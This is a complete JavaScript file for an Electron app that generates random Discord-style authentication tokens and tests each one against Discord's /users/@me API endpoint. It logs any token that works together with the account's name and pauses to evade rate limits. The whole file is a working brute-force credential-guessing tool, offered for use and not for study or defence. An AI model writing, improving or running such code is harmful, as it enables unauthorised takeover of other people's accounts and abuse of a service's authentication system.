const { ipcRenderer } = require('electron');
const axios = require('axios');

const resultsEl = document.getElementById('results');
const startBtn = document.getElementById('startBtn');
const countInput = document.getElementById('count');
const progressBar = document.getElementById('progress');
const checkedEl = document.getElementById('checked');
const validEl = document.getElementById('valid');
const invalidEl = document.getElementById('invalid');

let checked = 0;
let valid = 0;
let invalid = 0;
let running = false;

function log(message, type = 'info') {
  const entry = document.createElement('div');
  entry.className = `log-entry ${type}`;
  entry.textContent = message;
  resultsEl.appendChild(entry);
  resultsEl.scrollTop = resultsEl.scrollHeight;
}

function generateToken() {
  const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_-';
  const part1 = Array.from({length: 24}, () => chars[Math.floor(Math.random() * chars.length)]).join('');
  const part2 = Array.from({length: 6}, () => chars[Math.floor(Math.random() * chars.length)]).join('');
  const part3 = Array.from({length: 27}, () => chars[Math.floor(Math.random() * chars.length)]).join('');
  return `${part1}.${part2}.${part3}`;
}

async function checkToken(token) {
  try {
    const response = await axios.get('https://discord.com/api/v10/users/@me', {
      headers: {
        'Authorization': token,
        'User-Agent': 'Mozilla/5.0'
      },
      timeout: 10000
    });

    if (response.status === 200) {
      const user = response.data;
      const name = user.global_name || user.username || 'Unknown';
      return { valid: true, info: name };
    }
  } catch (error) {
    if (error.response?.status === 401) {
      return { valid: false, info: 'Invalid' };
    }
    if (error.response?.status === 429) {
      return { valid: null, info: 'Rate limited' };
    }
    return { valid: null, info: error.message };
  }
  return { valid: false, info: 'Unknown error' };
}

async function startProcess() {
  if (running) return;
  running = true;

  const count = parseInt(countInput.value);
  if (isNaN(count) || count < 1 || count > 5000) {
    alert('Please enter a number between 1 and 5000');
    running = false;
    return;
  }

  startBtn.disabled = true;
  startBtn.textContent = 'Running...';
  resultsEl.innerHTML = '';
  progressBar.style.width = '0%';

  checked = valid = invalid = 0;
  updateStats();

  log(`Starting generation and checking of ${count} tokens...`);

  for (let i = 0; i < count; i++) {
    const token = generateToken();
    log(`Checking: ${token}`, 'info');

    const result = await checkToken(token);

    checked++;
    if (result.valid === true) {
      valid++;
      log(`VALID TOKEN FOUND: ${token} | User: ${result.info}`, 'valid');
    } else if (result.valid === false) {
      invalid++;
      log(`Invalid token: ${token}`, 'invalid');
    } else {
      log(`Rate limited or error: ${token} | ${result.info}`, 'info');
      await new Promise(r => setTimeout(r, 6000));
    }

    updateStats();
    progressBar.style.width = `${(checked / count) * 100}%`;
    await new Promise(r => setTimeout(r, 1500));
  }

  log('Process completed.');
  startBtn.disabled = false;
  startBtn.textContent = 'Start Generation & Checking';
  running = false;
}

function updateStats() {
  checkedEl.textContent = checked;
  validEl.textContent = valid;
  invalidEl.textContent = invalid;
}

startBtn.addEventListener('click', startProcess);